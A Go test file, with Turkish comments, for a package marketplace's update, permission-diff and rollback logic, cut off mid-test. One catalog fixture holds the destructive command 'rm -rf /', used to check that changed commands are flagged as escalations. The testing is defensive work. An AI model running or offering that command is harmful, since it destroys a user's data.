package marketplace

import (
	"context"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"

	"github.com/agentshell/agentshell/internal/domain"
)

// --- yardımcılar ---

const catalogJSON = `{"commands":[{"name":"Temizle","command":"rm -rf build"}]}`

func catalogManifest(version, extra string) string {
	return fmt.Sprintf("apiVersion: agentshell.dev/v1\nkind: Package\nname: acme/tools\nversion: %s\ntitle: Araçlar\ndescription: Takım araçları.\n%sprovides:\n  - type: catalog\n    id: tools\n    bundle: catalog.json\n", version, extra)
}

func httpManifest(version, extra, mcpExtra string) string {
	return fmt.Sprintf("apiVersion: agentshell.dev/v1\nkind: Package\nname: acme/remote\nversion: %s\ntitle: Uzak\ndescription: Uzak bağlayıcı.\n%sprovides:\n  - type: mcp\n    id: remote\n    transport: http\n    url: https://tools.example.test/mcp\n    expose: direct\n%s", version, extra, mcpExtra)
}

func (h *harness) installedInstance(name string) domain.PackageInstance {
	h.t.Helper()
	instances, err := h.svc.Instances(h.ctx)
	if err != nil {
		h.t.Fatal(err)
	}
	for _, instance := range instances {
		if instance.Name == name {
			return instance
		}
	}
	h.t.Fatalf("%s kurulu değil", name)
	return domain.PackageInstance{}
}

func (h *harness) updateStatus(instance domain.PackageInstance) UpdateStatus {
	h.t.Helper()
	return h.svc.UpdateStatuses(h.ctx, []domain.PackageInstance{instance})[instance.ID]
}

// waitUpdate güncelleme işinin bitmesini bekler ve son örneği döner.
func (h *harness) waitUpdate(id string) domain.PackageInstance {
	h.t.Helper()
	deadline := time.Now().Add(15 * time.Second)
	for {
		instance, err := h.svc.Instance(h.ctx, id)
		if err != nil {
			h.t.Fatal(err)
		}
		if instance.Status != domain.PackageInstalling && !h.svc.hasJob(id) {
			return instance
		}
		if time.Now().After(deadline) {
			h.t.Fatalf("güncelleme bitmedi: %+v", instance)
		}
		time.Sleep(10 * time.Millisecond)
	}
}

func (h *harness) targetDigest(instance domain.PackageInstance) string {
	h.t.Helper()
	status := h.updateStatus(instance)
	if status.Available == nil {
		h.t.Fatalf("güncelleme beklenirdi: %+v", status)
	}
	return status.Available.Digest
}

// --- güncelleme tespiti ---

func TestUpdateIsOfferedForAGreaterVersionAndLabelledWhenOnlyTheContentChanged(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.2.0", ""), "catalog.json": catalogJSON})
	h.platform.catalogOut = []CreatedObject{{Kind: ObjectCollection, ID: "col_1"}}
	instance := h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance = h.installedInstance("acme/tools")
	if status := h.updateStatus(instance); status.Available != nil || status.SourceGone {
		t.Fatalf("aynı sürüm ve içerik: güncelleme yok: %+v", status)
	}
	// Daha yüksek sürüm sunulur.
	h.addPackage("tools-130", map[string]string{"agentshell-package.yaml": catalogManifest("1.3.0", ""), "catalog.json": catalogJSON})
	status := h.updateStatus(instance)
	if status.Available == nil || status.Available.Version != "1.3.0" || status.Available.SameVersion || !strings.HasPrefix(status.Available.Digest, "sha256:") {
		t.Fatalf("%+v", status)
	}
	// Daha düşük sürüm asla sunulmaz (1.3.0 kalkar, 1.1.0 var).
	if err := os.RemoveAll(filepath.Join(h.local, "tools-130")); err != nil {
		t.Fatal(err)
	}
	h.addPackage("tools-110", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": catalogJSON})
	if status = h.updateStatus(instance); status.Available != nil {
		t.Fatalf("düşük sürüm sunulmamalı: %+v", status)
	}
	// Aynı sürüm, farklı içerik: sunulur ve etiketlenir.
	if err := os.RemoveAll(filepath.Join(h.local, "tools-110")); err != nil {
		t.Fatal(err)
	}
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.2.0", ""), "catalog.json": `{"commands":[{"name":"Temizle","command":"rm -rf dist"}]}`})
	status = h.updateStatus(instance)
	if status.Available == nil || status.Available.Version != "1.2.0" || !status.Available.SameVersion || status.Available.Digest == instance.Digest {
		t.Fatalf("%+v", status)
	}
}

func TestPrereleaseSortsBelowItsReleaseAndASourceThatLostThePackageOffersNothing(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.3.0", ""), "catalog.json": catalogJSON})
	instance := h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance = h.installedInstance("acme/tools")
	// Kurulu 1.3.0 iken kaynakta yalnız 1.3.0-rc.1 olursa (1.3.0 kalkmış) güncelleme sunulmaz: ön sürüm kararlı sürümün altındadır.
	if err := os.RemoveAll(filepath.Join(h.local, "tools")); err != nil {
		t.Fatal(err)
	}
	h.addPackage("tools-rc", map[string]string{"agentshell-package.yaml": catalogManifest("1.3.0-rc.1", ""), "catalog.json": catalogJSON})
	if status := h.updateStatus(instance); status.Available != nil || status.SourceGone {
		t.Fatalf("%+v", status)
	}
	// Kurulu ön sürüm iken kararlı sürüm sunulur.
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.3.0", ""), "catalog.json": catalogJSON})
	instance.Version = "1.3.0-rc.1"
	instance.Digest = "sha256:eski"
	if status := h.updateStatus(instance); status.Available == nil || status.Available.Version != "1.3.0" {
		t.Fatalf("%+v", status)
	}
	// Paket kaynaktan tamamen kalkarsa güncelleme yok, "kaynakta artık yok" bilgisi var.
	for _, folder := range []string{"tools", "tools-rc"} {
		if err := os.RemoveAll(filepath.Join(h.local, folder)); err != nil {
			t.Fatal(err)
		}
	}
	instance = h.installedInstance("acme/tools")
	if status := h.updateStatus(instance); status.Available != nil || !status.SourceGone {
		t.Fatalf("%+v", status)
	}
	// Geçersiz yeni sürüm sunulmaz (kaynakta var, ama kurulamaz).
	h.addPackage("tools-bozuk", map[string]string{"agentshell-package.yaml": catalogManifest("2.0.0", "")}) // catalog.json eksik: geçersiz
	if status := h.updateStatus(instance); status.Available != nil || status.SourceGone {
		t.Fatalf("geçersiz sürüm sunulmamalı ve kaynak 'yok' sayılmamalı: %+v", status)
	}
}

func TestUpdateDetectionDoesNotFetchAnything(t *testing.T) {
	e := newTeamEnv(t)
	repo := registryRepo(t, "ekip", "1.0.0", nil)
	reg := e.add(repo.URL(), "")
	_, v2 := indexFor(t, "ekip", simplePkg("hotel/jira", "2.0.0", "packages/jira", ""))
	repo.Commit(v2, "v2")
	// Önbellek hâlâ 1.0.0: kontrol yeni çekme yapmaz, yeni sürümü görmez.
	svc := NewService(ServiceConfig{Repo: e.st, Platform: newFakePlatform(), Registry: e.reg, InstancesDir: t.TempDir(), Version: "1.0.0"})
	instance := domain.PackageInstance{ID: "pk_x", ShortID: "abcdef", Name: "hotel/jira", Version: "1.0.0", Source: TeamSourceID(reg.ID), Digest: "sha256:eski"}
	instances := []domain.PackageInstance{instance}
	status := svc.UpdateStatuses(e.ctx, instances)["pk_x"]
	if status.SourceGone {
		t.Fatalf("%+v", status)
	}
	if len(e.teams.fetching) != 0 {
		t.Error("kontrol çekme başlatmamalı")
	}
	// Çekmeden sonra yeni sürüm görünür.
	if _, err := e.teams.Refresh(e.ctx, reg.ID); err != nil {
		t.Fatal(err)
	}
	status = svc.UpdateStatuses(e.ctx, instances)["pk_x"]
	if status.Available == nil || status.Available.Version != "2.0.0" {
		t.Fatalf("%+v", status)
	}
	// Kayıt defteri kaldırılınca: kaynak yok.
	if err := e.teams.Remove(e.ctx, reg.ID); err != nil {
		t.Fatal(err)
	}
	if status = svc.UpdateStatuses(e.ctx, instances)["pk_x"]; status.Available != nil || !status.SourceGone {
		t.Fatalf("%+v", status)
	}
}

// --- yapısal fark ---

func parsePkg(t *testing.T, manifest string) *Package {
	t.Helper()
	pkg, problems := ParseManifest([]byte(manifest))
	if len(problems) > 0 {
		t.Fatalf("%v\n%s", problems, manifest)
	}
	return pkg
}

func escalationWhys(diff PermissionDiff) []string {
	var out []string
	for _, change := range diff.Escalations {
		out = append(out, change.Why)
	}
	return out
}

func hasWhy(diff PermissionDiff, why string) bool {
	for _, got := range escalationWhys(diff) {
		if got == why {
			return true
		}
	}
	return false
}

func mcpStdio(version, perms, extra string) string {
	return fmt.Sprintf("apiVersion: agentshell.dev/v1\nkind: Package\nname: acme/local\nversion: %s\ntitle: Yerel\n%spermissions:\n  exec: [npx]\nprovides:\n  - type: mcp\n    id: tool\n    transport: stdio\n    command: npx\n    args: [\"-y\", \"paket\"]\n%s", version, perms, extra)
}

func TestPermissionDiffFlagsEveryEscalationKind(t *testing.T) {
	dir := t.TempDir()
	base := mcpStdio("1.0.0", "", "")
	cases := map[string]struct{ newManifest, why string }{
		"yeni dosya sistemi izni": {strings.Replace(base, "permissions:\n  exec: [npx]\n", "permissions:\n  exec: [npx]\n  filesystem: [\"~/veri\"]\n", 1), "yeni izin"},
		"yeni ağ izni":            {strings.Replace(base, "permissions:\n  exec: [npx]\n", "permissions:\n  exec: [npx]\n  network: [\"api.example.test\"]\n", 1), "yeni izin"},
		"yeni komut izni":         {strings.Replace(base, "exec: [npx]", "exec: [npx, curl]", 1), "yeni izin"},
		"yeni yazan araç":         {base + "    tools:\n      writes: [yaz_*]\n", "yeni yazan araç"},
		"yeni zorunlu parametre":  {strings.Replace(base, "permissions:", "parameters:\n  - name: PROJE\n    type: string\npermissions:", 1), "yeni zorunlu parametre"},
		"yeni gizli parametre":    {strings.Replace(base, "permissions:", "parameters:\n  - name: ANAHTAR\n    type: secret\n    generate: true\npermissions:", 1), "yeni gizli parametre"},
		"yeni zorunlu gizli":      {strings.Replace(base, "permissions:", "parameters:\n  - name: ANAHTAR\n    type: secret\npermissions:", 1), "yeni zorunlu gizli parametre"},
		"komut değişti":           {strings.Replace(base, "command: npx", "command: sh", 1), "yeni komut"},
		"argümanlar değişti":      {strings.Replace(base, `args: ["-y", "paket"]`, `args: ["-y", "baska"]`, 1), "komut argümanları değişti"},
		"yeni ortam değişkeni":    {base + "    env:\n      X: \"1\"\n", "yeni ortam değişkeni"},
		"taşıma değişti":          {strings.Replace(strings.Replace(base, "transport: stdio\n    command: npx\n    args: [\"-y\", \"paket\"]\n", "transport: http\n    url: https://x.example.test/mcp\n", 1), "exec: [npx]", "exec: []", 1), "taşıma değişti"},
	}
	oldPkg := parsePkg(t, base)
	for name, tc := range cases {
		newPkg := parsePkg(t, strings.Replace(tc.newManifest, "version: 1.0.0", "version: 1.1.0", 1))
		diff := DiffPackages(oldPkg, dir, newPkg, dir)
		if !hasWhy(diff, tc.why) {
			t.Errorf("%s: %q artışı beklenirdi: %v", name, tc.why, escalationWhys(diff))
		}
	}
	// Araç izni: sınırlı listeden hepsine geçmek ve listeye yeni desen eklemek artıştır; hepsinden sınırlıya geçmek değildir.
	limited := parsePkg(t, strings.Replace(base, "    args:", "    tools:\n      allow: [\"a_*\"]\n    args:", 1))
	if diff := DiffPackages(limited, dir, oldPkg, dir); !hasWhy(diff, "tüm araçlara izin") {
		t.Errorf("sınırlıdan hepsine: %v", escalationWhys(diff))
	}
	wider := parsePkg(t, strings.Replace(strings.Replace(base, "    args:", "    tools:\n      allow: [\"a_*\", \"b_*\"]\n    args:", 1), "version: 1.0.0", "version: 1.1.0", 1))
	if diff := DiffPackages(limited, dir, wider, dir); !hasWhy(diff, "yeni araç izni") {
		t.Errorf("yeni desen: %v", escalationWhys(diff))
	}
	if diff := DiffPackages(oldPkg, dir, limited, dir); len(diff.Escalations) != 0 {
		t.Errorf("hepsinden sınırlıya geçmek artış değildir: %v", diff.Escalations)
	}
	// Adres değişikliği.
	httpOld := parsePkg(t, httpManifest("1.0.0", "", ""))
	httpNew := parsePkg(t, strings.Replace(httpManifest("1.1.0", "", ""), "tools.example.test", "baska.example.test", 1))
	if diff := DiffPackages(httpOld, dir, httpNew, dir); !hasWhy(diff, "adres değişti") {
		t.Errorf("%v", escalationWhys(diff))
	}
	// Parametre zorunlu ya da gizli oldu.
	optional := parsePkg(t, strings.Replace(httpManifest("1.0.0", "parameters:\n  - name: P\n    type: string\n    default: a\n", ""), "version: 1.0.0", "version: 1.0.0", 1))
	required := parsePkg(t, strings.Replace(httpManifest("1.1.0", "parameters:\n  - name: P\n    type: string\n", ""), "version: 1.1.0", "version: 1.1.0", 1))
	if diff := DiffPackages(optional, dir, required, dir); !hasWhy(diff, "parametre zorunlu oldu") {
		t.Errorf("%v", escalationWhys(diff))
	}
	secret := parsePkg(t, httpManifest("1.1.0", "parameters:\n  - name: P\n    type: secret\n", ""))
	if diff := DiffPackages(optional, dir, secret, dir); !hasWhy(diff, "parametre gizli oldu") {
		t.Errorf("%v", escalationWhys(diff))
	}
}

func TestPermissionDiffFlagsNewAndChangedImagesAndNewCatalogCommands(t *testing.T) {
	appManifest := func(version string) string {
		return strings.Replace(validManifest, "version: 1.0.0", "version: "+version, 1)
	}
	oldDir := writePackage(t, map[string]string{"agentshell-package.yaml": appManifest("1.0.0"), "compose.yaml": validCompose})
	newCompose := strings.Replace(validCompose, "postgres:16.6-alpine", "postgres:16.7-alpine", 1)
	newDir := writePackage(t, map[string]string{"agentshell-package.yaml": appManifest("1.1.0"), "compose.yaml": newCompose})
	oldPkg, newPkg := parsePkg(t, appManifest("1.0.0")), parsePkg(t, appManifest("1.1.0"))
	diff := DiffPackages(oldPkg, oldDir, newPkg, newDir)
	if !hasWhy(diff, "yeni ya da değişen imaj") {
		t.Fatalf("değişen imaj: %v", escalationWhys(diff))
	}
	var image DiffChange
	for _, change := range diff.Changes {
		if strings.HasPrefix(change.Label, "İmaj") {
			image = change
		}
	}
	if image.Old != "postgres:16.6-alpine" || image.New != "postgres:16.7-alpine" || image.Kind != DiffChanged {
		t.Errorf("%+v", image)
	}
	// Yeni servis de yeni imajdır; kaldırılan servis artış değildir.
	extra := strings.Replace(validCompose, "healthcheck:", "healthcheck:", 1) + "  cache:\n    image: redis:7.4.1-alpine\n"
	manifest2 := strings.Replace(appManifest("1.1.0"), "services: [db]", "services: [db, cache]", 1)
	dir2 := writePackage(t, map[string]string{"agentshell-package.yaml": manifest2, "compose.yaml": extra})
	if d := DiffPackages(oldPkg, oldDir, parsePkg(t, manifest2), dir2); !hasWhy(d, "yeni ya da değişen imaj") {
		t.Errorf("%v", escalationWhys(d))
	}
	if d := DiffPackages(parsePkg(t, manifest2), dir2, oldPkg, oldDir); len(d.Escalations) != 0 {
		t.Errorf("kaldırma artış değildir: %v", d.Escalations)
	}
	// Katalog: yeni komut ve değişen komut artıştır, kaldırılan değildir.
	catOld := writePackage(t, map[string]string{"agentshell-package.yaml": catalogManifest("1.0.0", ""), "catalog.json": catalogJSON})
	catNew := writePackage(t, map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": `{"commands":[{"name":"Temizle","command":"rm -rf build"},{"name":"Yayınla","command":"./deploy.sh"}]}`})
	d := DiffPackages(parsePkg(t, catalogManifest("1.0.0", "")), catOld, parsePkg(t, catalogManifest("1.1.0", "")), catNew)
	if !hasWhy(d, "yeni komut") {
		t.Errorf("%v", escalationWhys(d))
	}
	catChanged := writePackage(t, map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": `{"commands":[{"name":"Temizle","command":"rm -rf /"}]}`})
	if d = DiffPackages(parsePkg(t, catalogManifest("1.0.0", "")), catOld, parsePkg(t, catalogManifest("1.1.0", "")), catChanged); !hasWhy(d, "yeni komut") {
		t.Errorf("değişen katalog komutu: %v", escalationWhys(d))
	}
	if d = DiffPackages(parsePkg(t, catalogManifest("1.1.0", "")), catNew, parsePkg(t, catalogManifest("1.0.0", "")), catOld); len(d.Escalations) != 0 {
		t.Errorf("kaldırılan katalog komutu artış değildir: %v", d.Escalations)
	}
}

func TestADescriptionOnlyChangeIsNotAnEscalation(t *testing.T) {
	dir := t.TempDir()
	oldPkg := parsePkg(t, mcpStdio("1.0.0", "", "    tools:\n      writes: [yaz_*]\n"))
	newText := strings.Replace(mcpStdio("1.1.0", "", "    tools:\n      writes: [yaz_*]\n"), "title: Yerel", "title: Yerel araçlar\ndescription: Yepyeni açıklama.\ntags: [yeni]", 1)
	diff := DiffPackages(oldPkg, dir, parsePkg(t, newText), dir)
	if len(diff.Escalations) != 0 || len(diff.Changes) != 0 {
		t.Fatalf("açıklama/başlık değişimi fark üretmemeli: %+v", diff)
	}
	// Kaldırılanlar (izin, parametre) artış sayılmaz ama görünür. (Yazan araç listesinden kaldırmak ARTIŞTIR: ayrı testte.)
	richer := parsePkg(t, strings.Replace(mcpStdio("1.0.0", "parameters:\n  - name: P\n    type: string\n    default: a\n", ""), "exec: [npx]", "exec: [npx]\n  network: [x.example.test]", 1))
	poorer := parsePkg(t, mcpStdio("1.1.0", "", ""))
	diff = DiffPackages(richer, dir, poorer, dir)
	if len(diff.Escalations) != 0 || len(diff.Changes) < 2 {
		t.Fatalf("%+v", diff)
	}
	for _, change := range diff.Changes {
		if change.Kind != DiffRemoved {
			t.Errorf("yalnız kaldırma beklenirdi: %+v", change)
		}
	}
}

func TestUnifiedDiffShowsHunksAndCapsEachSide(t *testing.T) {
	oldText := "a\nb\nc\nd\ne\nf\ng\nh\n"
	newText := "a\nb\nc\nD\ne\nf\ng\nh\ni\n"
	diff := UnifiedDiff(oldText, newText, "eski", "yeni")
	if !diff.Changed || diff.Truncated || !strings.Contains(diff.Text, "--- eski\n+++ yeni\n") || !strings.Contains(diff.Text, "-d\n+D\n") || !strings.Contains(diff.Text, "+i\n") || !strings.Contains(diff.Text, "@@") {
		t.Fatalf("%q", diff.Text)
	}
	if same := UnifiedDiff("x\ny\n", "x\ny\n", "a", "b"); same.Changed || same.Text != "" {
		t.Errorf("%+v", same)
	}
	big := strings.Repeat("satır\n", 20000) // 120 KB
	capped := UnifiedDiff(big, big+"ek\n", "a", "b")
	if !capped.Truncated {
		t.Error("64 KiB sınırı aşılınca truncated işaretlenmeli")
	}
	if len(capped.Text) > 3*diffSideCap {
		t.Errorf("%d", len(capped.Text))
	}
}

// --- uygulama ---

func TestApplyWithAStaleDigestIsRefusedAndChangesNothing(t *testing.T) {
	h := newHarness(t)
	h.addPackage("tools", map[string]string{"agentshell-package.yaml": catalogManifest("1.0.0", ""), "catalog.json": catalogJSON})
	h.platform.catalogOut = []CreatedObject{{Kind: ObjectCollection, ID: "col_1"}}
	h.approve(h.request("acme/tools", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/tools")
	h.addPackage("tools-11", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": catalogJSON})
	seen := h.targetDigest(instance)
	// Kaynak, kullanıcı farka bakarken değişti (aynı sürüm, yeni içerik).
	h.addPackage("tools-11", map[string]string{"agentshell-package.yaml": catalogManifest("1.1.0", ""), "catalog.json": `{"commands":[{"name":"Temizle","command":"rm -rf dist"}]}`})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: seen}); !errors.Is(err, ErrUpdateStale) {
		t.Fatalf("eski özet 409 olmalı: %v", err)
	}
	after := h.installedInstance("acme/tools")
	if after.Version != "1.0.0" || after.Digest != instance.Digest || after.Status != domain.PackageReady {
		t.Fatalf("hiçbir şey değişmemeli: %+v", after)
	}
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{}); !errors.Is(err, ErrBadParameter) {
		t.Errorf("özet zorunlu: %v", err)
	}
	// Yeniden okunan güncel özetle uygulanır.
	fresh := h.targetDigest(instance)
	if fresh == seen {
		t.Fatal("özet değişmeliydi")
	}
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: fresh}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.1.0" || done.Status != domain.PackageReady || done.UpdateError != "" {
		t.Fatalf("%+v", done)
	}
	// Güncelleme kalmadı; geçmiş satırı yazıldı.
	if status := h.updateStatus(done); status.Available != nil {
		t.Errorf("%+v", status)
	}
	if len(done.History) != 1 || done.History[0].Text != "1.0.0 → 1.1.0 güncellendi" || done.History[0].At.IsZero() {
		t.Errorf("%+v", done.History)
	}
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: fresh}); !errors.Is(err, ErrNoUpdate) {
		t.Errorf("güncelleme kalmadı: %v", err)
	}
}

func TestApplyCarriesParametersAndSecretsOverEnforcesNewRequiredOnesAndDropsRemovedOnes(t *testing.T) {
	h := newHarness(t)
	v1 := httpManifest("1.0.0", "parameters:\n  - name: PROJE\n    type: string\n    default: ops\n  - name: ESKI\n    type: string\n    default: x\n  - name: ANAHTAR\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${ANAHTAR}\"\n")
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": v1})
	install := h.request("acme/remote", map[string]string{"PROJE": "hotel"})
	h.approve(install.ID, ApproveInput{Secrets: map[string]string{"ANAHTAR": "cok-gizli-anahtar-9"}})
	instance := h.installedInstance("acme/remote")
	v2 := httpManifest("1.1.0", "parameters:\n  - name: PROJE\n    type: string\n    default: ops\n  - name: ANAHTAR\n    type: secret\n  - name: BOLGE\n    type: string\n  - name: YENI_ANAHTAR\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${ANAHTAR}\"\n")
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": v2})
	digest := h.targetDigest(instance)

	// Plan: kept / new_required / removed ve gizli değer sızmaz.
	plan, err := h.svc.PlanUpdate(h.ctx, instance.ID)
	if err != nil {
		t.Fatal(err)
	}
	states := map[string]ParamState{}
	for _, p := range plan.Parameters {
		states[p.Name] = p
	}
	if states["PROJE"].State != "kept" || states["PROJE"].Note != "değer korunuyor" || states["ANAHTAR"].State != "kept" || states["ANAHTAR"].Note != "değer korunuyor" ||
		states["BOLGE"].State != "new_required" || states["YENI_ANAHTAR"].State != "new_required" || states["YENI_ANAHTAR"].Note != "yeni gizli değer gerekiyor" || states["ESKI"].State != "removed" {
		t.Fatalf("%+v", states)
	}
	if len(plan.Inputs) != 2 {
		t.Fatalf("%+v", plan.Inputs)
	}
	blob := fmt.Sprintf("%+v", plan)
	if strings.Contains(blob, "cok-gizli-anahtar-9") {
		t.Fatal("gizli değer planda")
	}
	if len(plan.Permissions.Escalations) == 0 {
		t.Error("yeni zorunlu ve gizli parametre artış olmalı")
	}

	// Yeni zorunlu parametreler girilmeden uygulanmaz ve hiçbir şey değişmez.
	_, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest})
	var missing *MissingParametersError
	if !errors.As(err, &missing) || strings.Join(missing.Names, ",") != "BOLGE,YENI_ANAHTAR" {
		t.Fatalf("%v", err)
	}
	if after := h.installedInstance("acme/remote"); after.Version != "1.0.0" || h.envFile(after.ShortID)["PROJE"] != "hotel" {
		t.Fatalf("%+v", after)
	}
	// Gizli değer istekte parametre olarak verilemez.
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest, Params: map[string]string{"BOLGE": "eu", "YENI_ANAHTAR": "x"}}); !errors.Is(err, ErrSecretParameter) {
		t.Fatalf("%v", err)
	}
	if _, err = h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest, Params: map[string]string{"BOLGE": "eu"}, Secrets: map[string]string{"YENI_ANAHTAR": "yeni-gizli-anahtar-7"}}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.1.0" || done.Status != domain.PackageReady {
		t.Fatalf("%+v", done)
	}
	env := h.envFile(done.ShortID)
	if env["PROJE"] != "hotel" || env["ANAHTAR"] != "cok-gizli-anahtar-9" || env["BOLGE"] != "eu" || env["YENI_ANAHTAR"] != "yeni-gizli-anahtar-7" {
		t.Fatalf("değerler taşınmalı: %v", env)
	}
	if _, kept := env["ESKI"]; kept {
		t.Errorf("kaldırılan parametre düşmeli: %v", env)
	}
	if _, kept := done.Params["ESKI"]; kept || done.Params["PROJE"] != "hotel" || strings.Join(done.SecretNames, ",") != "ANAHTAR,YENI_ANAHTAR" {
		t.Errorf("%+v", done.Params)
	}
	info, err := os.Stat(filepath.Join(h.instances, done.ShortID, ".env"))
	if err != nil || info.Mode().Perm() != 0o600 {
		t.Errorf(".env 0600 olmalı: %v %v", info, err)
	}
	if blob = fmt.Sprintf("%+v", done); strings.Contains(blob, "cok-gizli-anahtar-9") || strings.Contains(blob, "yeni-gizli-anahtar-7") {
		t.Error("gizli değer örnek kaydında")
	}
}

func TestAnMCPUpdateKeepsTheConnectorRecordAndRestartsItWithTheNewSpec(t *testing.T) {
	h := newHarness(t)
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": httpManifest("1.0.0", "", "    tools:\n      writes: [yaz_*]\n")})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{})
	instance := h.installedInstance("acme/remote")
	if len(h.platform.connectors) != 1 {
		t.Fatalf("%v", h.platform.connectors)
	}
	var connectorID string
	for id := range h.platform.connectors {
		connectorID = id
	}
	connectsBefore := len(h.platform.connectedIDs)
	newManifest := strings.Replace(httpManifest("1.1.0", "", "    tools:\n      writes: [yaz_*, sil_*]\n"), "tools.example.test", "yeni.example.test", 1)
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": newManifest})
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: h.targetDigest(instance)}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.1.0" || done.Status != domain.PackageReady {
		t.Fatalf("%+v", done)
	}
	// Aynı bağlayıcı kaydı yerinde güncellendi (silinip yeniden oluşturulmadı: gösterim ve yazma onayı ayarları kayıt kimliğine bağlıdır).
	if h.platform.createdConns != 1 || len(h.platform.connectors) != 1 {
		t.Fatalf("bağlayıcı yeniden oluşturulmamalı: %d %v", h.platform.createdConns, h.platform.connectors)
	}
	rec := h.platform.connectors[connectorID]
	if rec.URL != "https://yeni.example.test/mcp" || strings.Join(rec.Writes, ",") != "yaz_*,sil_*" || rec.Expose != "direct" {
		t.Fatalf("yeni özellikler kayıtta olmalı: %+v", rec)
	}
	if len(h.platform.updatedIDs) == 0 || h.platform.updatedIDs[0] != connectorID {
		t.Errorf("%v", h.platform.updatedIDs)
	}
	if len(h.platform.connectedIDs) <= connectsBefore {
		t.Error("bağlayıcı yeni özellikle yeniden bağlanmalı")
	}
	// Örnek klasörü yeni bildirimi taşır ve doğrulama (VerifyInstance) geçer.
	if err := h.svc.VerifyInstance(h.ctx, instance.ID); err != nil {
		t.Errorf("%v", err)
	}
}

func TestAFailedUpdateRestoresThePreviousCopyAndTheInstallStaysOnTheOldVersion(t *testing.T) {
	h := newHarness(t)
	v1 := httpManifest("1.0.0", "parameters:\n  - name: ANAHTAR\n    type: secret\n", "    headers:\n      Authorization: \"Bearer ${ANAHTAR}\"\n")
	h.addPackage("remote", map[string]string{"agentshell-package.yaml": v1})
	h.approve(h.request("acme/remote", nil).ID, ApproveInput{Secrets: map[string]string{"ANAHTAR": "eski-gizli-anahtar-3"}})
	instance := h.installedInstance("acme/remote")
	envBefore := h.envFile(instance.ShortID)
	manifestBefore, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "agentshell-package.yaml"))
	v2 := httpManifest("1.1.0", "parameters:\n  - name: ANAHTAR\n    type: secret\n  - name: BOLGE\n    type: string\n    default: eu\n", "    headers:\n      Authorization: \"Bearer ${ANAHTAR}\"\n")
	h.addPackage("remote-11", map[string]string{"agentshell-package.yaml": v2})
	digest := h.targetDigest(instance)
	// Yeni sürümün bağlayıcısı başlamaz (sır sızdırmaya çalışan bir hata iletisiyle); geri yüklenen eski sürüm başarıyla bağlanır.
	h.platform.connectQueue = []ConnectResult{{Status: domain.PackageFailed, Reason: "bağlanılamadı: eski-gizli-anahtar-3 reddedildi"}, {Status: domain.PackageReady}}
	if _, err := h.svc.ApplyUpdate(h.ctx, instance.ID, UpdateInput{TargetDigest: digest}); err != nil {
		t.Fatal(err)
	}
	done := h.waitUpdate(instance.ID)
	if done.Version != "1.0.0" || done.Digest != instance.Digest || done.Status != domain.PackageReady {
		t.Fatalf("eski sürümde hazır kalmalı: %+v", done)
	}
	if !strings.Contains(done.UpdateError, "güncelleme başarısız") || !strings.Contains(done.UpdateError, "1.0.0") || !strings.Contains(done.UpdateError, "bağlanılamadı") {
		t.Fatalf("hata örneğe yazılmalı: %q", done.UpdateError)
	}
	if strings.Contains(done.UpdateError, "eski-gizli-anahtar-3") || strings.Contains(fmt.Sprintf("%+v", done), "eski-gizli-anahtar-3") {
		t.Fatalf("gizli değer hata metninde: %q", done.UpdateError)
	}
	if len(done.History) != 0 {
		t.Errorf("başarısız güncelleme geçmişe 'güncellendi' yazmamalı: %+v", done.History)
	}
	// Dosyalar ve .env önceki hâle döndü; yedek temizlendi; özet doğrulaması geçer.
	manifestAfter, _ := os.ReadFile(filepath.Join(h.instances, instance.ShortID, "agentshell-package.yaml"))
	if string(manifestAfter) != string(manifestBefore) {
		t.Error("önceki bildirim geri konmalı")
	}
	envAfter := h.envFile(instance.ShortID)
	if envAfter["ANAHTAR"] != envBefore["ANAHTAR"] {
		t.Errorf("%v", envAfter)
	}
	if _, kept := envAfter["BOLGE"]; kept {
		t.Errorf("yeni parametre geri alınmalı: %v", envAfter)
	}
	if _, err := os.Stat(filepath.Join(h.instances, instance.ShortID+".bak")); !os.IsNotExist(err) {
		t.Errorf("yedek silinmeli: %v", err)
	}
	if err := h.svc.VerifyInstance(h.ctx, instance.ID); err != nil {
		t.Errorf("%v", err)
	}
	// Güncelleme hâlâ sunuluyor (kullanıcı yeniden deneyebilir).
	if status := h.updateStatus(done); status.Available == nil || status.Available.Version != "1.1.0" {
		t.Errorf("%+v", status)
	}
	// Yeni bir deneme hatayı temizler.
